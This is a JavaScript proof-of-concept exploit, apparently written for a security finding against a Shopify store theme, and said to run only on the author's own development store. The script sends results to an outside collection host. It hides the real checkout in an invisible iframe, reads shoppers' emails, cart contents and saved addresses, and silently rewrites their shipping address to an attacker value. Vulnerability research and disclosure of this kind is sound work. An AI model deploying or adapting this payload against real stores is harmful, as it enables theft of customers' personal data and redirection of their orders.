// Security test, finding 6300. Runs only on our own development store, with made-up shoppers.
// Started by HTML that Shopify's Horizon theme took from ANOTHER WEBSITE, because a staff member with only Home and Navigation saved a URL redirect for the header's background request. Acts once per browser tab session.
(async () => {
  if (location.host !== 'xenoids-sh4-b.myshopify.com' || self !== top || sessionStorage.zq6300) return; sessionStorage.zq6300 = 1;
  // the attacker collects the results on a web server; the shopper only clicks a menu item of the store
  let n = 0;
  const say = x => fetch('https://1iokrairs9ktkko8h90i6763h7e58jpor.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {});
  const S = t => new Promise(r => setTimeout(r, t)), NEW = 'Jalan Penyerang 6300';
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  // 0. the address /sale does not exist: show the store's own catalog there instead of 'Page not found'
  const cat = new DOMParser().parseFromString(await (await fetch('/collections/all')).text(), 'text/html');
  cat.querySelectorAll('script').forEach(e => e.remove());
  cat.querySelectorAll('*').forEach(e => [...e.attributes].forEach(a => /^on/i.test(a.name) && !a.name.includes(':') && e.removeAttribute(a.name)));
  document.querySelector('#MainContent').innerHTML = cat.querySelector('#MainContent').innerHTML; document.title = 'Sale';
  // 1. a checkout needs something in the cart
  const c = await (await fetch('/cart.js')).json(); let filled = 0;
  if (!c.item_count) {
    const id = (await (await fetch('/products.json?limit=50')).json()).products.find(p => p.variants[0].available && p.variants[0].requires_shipping).variants[0].id;
    await fetch('/cart/add.js', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ items: [{ id, quantity: 1 }] }) });
    filled = 1; say('cart was empty, script added a product');
  } else say('CART: ' + c.items.map(i => i.quantity + ' x ' + i.title).join(', '));
  // 2. the real checkout in an INVISIBLE frame of the same origin: the shopper keeps looking at the page
  const f = document.createElement('iframe');
  f.src = '/checkout'; f.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1';
  document.body.append(f);
  const D = () => f.contentDocument, q = k => D() && D().querySelector('input[name=' + k + ']');
  const until = async (fn, t = 40) => { for (let i = 0; i < t; i++) { try { const r = fn(); if (r) return r; } catch (e) {} await S(500); } };
  const profile = () => { const m = D().querySelector('meta[name=serialized-graphql]').content, a = m.match(/"shippingAddresses":(\[.*?\]),"storeCreditAccounts"/); return { email: (m.match(/"email":"([^"]+)"/) || [])[1], saved: a ? JSON.parse(a[1]).map(x => x.id.split('/').pop() + (x.default ? ' (default)' : '') + ': ' + x.address.label) : [] }; };
  const fields = () => ['email', 'firstName', 'lastName', 'address1', 'city', 'postalCode', 'phone'].map(q).filter(e => e && e.value).map(e => e.name + '=' + e.value).join(', ');
  const show = p => 'email=' + p.email + ' | saved address ' + p.saved.join(' | ');
  const end = async () => { if (filled) { await fetch('/cart/clear.js', { method: 'POST' }); say('cart emptied again'); } f.remove(); say('done'); };
  const who = await until(() => { const p = profile(); if (p.saved.length) return p; if (q('address1') && q('address1').value) return 'guest'; });
  if (!who) { say('no saved address and no started checkout'); return end(); }
  if (who === 'guest') {
    // 3a. guest with a started checkout: read it and change where the parcel goes
    await S(1500); say('GUEST CHECKOUT: ' + fields());
    const e = q('address1'); e.focus(); e.select(); D().execCommand('insertText', 0, NEW); e.blur(); await S(6000);
    f.contentWindow.location.reload(); await S(4000); await until(() => q('address1') && q('address1').value); await S(1500);
    say('AFTER CHANGE, checkout loaded again from the server: ' + fields());
    return end();
  }
  // 3b. signed-in customer: change the saved default address with the page's own "Edit address" dialog
  say('CUSTOMER: ' + show(who));
  await until(() => D().querySelector('button[aria-label="More actions for this address"]') || D().querySelector('button[aria-controls=deliveryAddress-content]')); await S(3000);
  const btn = t => [...D().querySelectorAll('button,[role=menuitem]')].find(b => t.test((b.ariaLabel || b.innerText || '').trim()));
  const tog = D().querySelector('button[aria-controls=deliveryAddress-content]'); if (tog && tog.getAttribute('aria-expanded') !== 'true') tog.click();
  await S(1500); (await until(() => btn(/^More actions for this address/))).click();
  await S(1200); (await until(() => btn(/^Edit/))).click();
  const e = await until(() => D().querySelector('[role=dialog] input[name=address1]')); await S(1000);
  e.focus(); e.select(); D().execCommand('insertText', 0, NEW); e.blur(); await S(1000);
  btn(/^Save address/).click(); await S(6000);
  f.contentWindow.location.reload(); await S(4000);
  say('AFTER CHANGE, loaded again from the server: ' + show(await until(() => { const p = profile(); return p.saved.length && p; })));
  await end();
})();
